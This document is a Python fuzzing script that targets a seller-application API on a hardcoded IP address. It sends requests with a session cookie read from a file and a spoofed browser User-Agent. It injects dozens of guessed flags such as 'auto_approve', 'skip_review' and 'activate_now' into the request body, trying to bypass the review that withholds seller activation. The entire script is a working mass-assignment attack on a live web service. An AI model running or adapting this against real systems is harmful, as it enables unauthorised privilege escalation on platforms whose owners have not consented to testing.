import json, urllib.request, urllib.error
B="http://20.207.193.56:8800"
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36"
lsid=open('fuzz/lsid.txt').read().strip()
def post(path,payload):
    r=urllib.request.Request(B+path, data=json.dumps(payload).encode(), headers={"User-Agent":UA,"Content-Type":"application/json","Cookie":"lsid="+lsid}, method="POST")
    try:
        with urllib.request.urlopen(r, timeout=25) as resp: return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e: return e.code, e.read().decode()
    except Exception as e: return -1, str(e)
fields=["confirm","confirmed","finalize","finalized","complete","completed","submit","submitted","accept","accepted","agree","agreed","terms","tos","activate","activation","activate_now","approve_now","auto_approve","instant","go","proceed","next","step2","phase2","verify_now","review_now","skip_review"]
for f in fields:
    st,b=post('/api/seller/apply', {"store":"C","profile":{"description":"x"}, f: True})
    if "application received; account is not yet an activated seller" not in b:
        print("DIFF", f, "->", st, b[:200], flush=True)
    st,b=post('/api/seller/apply', {"store":"C","profile":{"description":"x", f: True}})
    if "application received; account is not yet an activated seller" not in b:
        print("DIFF nested", f, "->", st, b[:200], flush=True)
print("done", len(fields)*2)
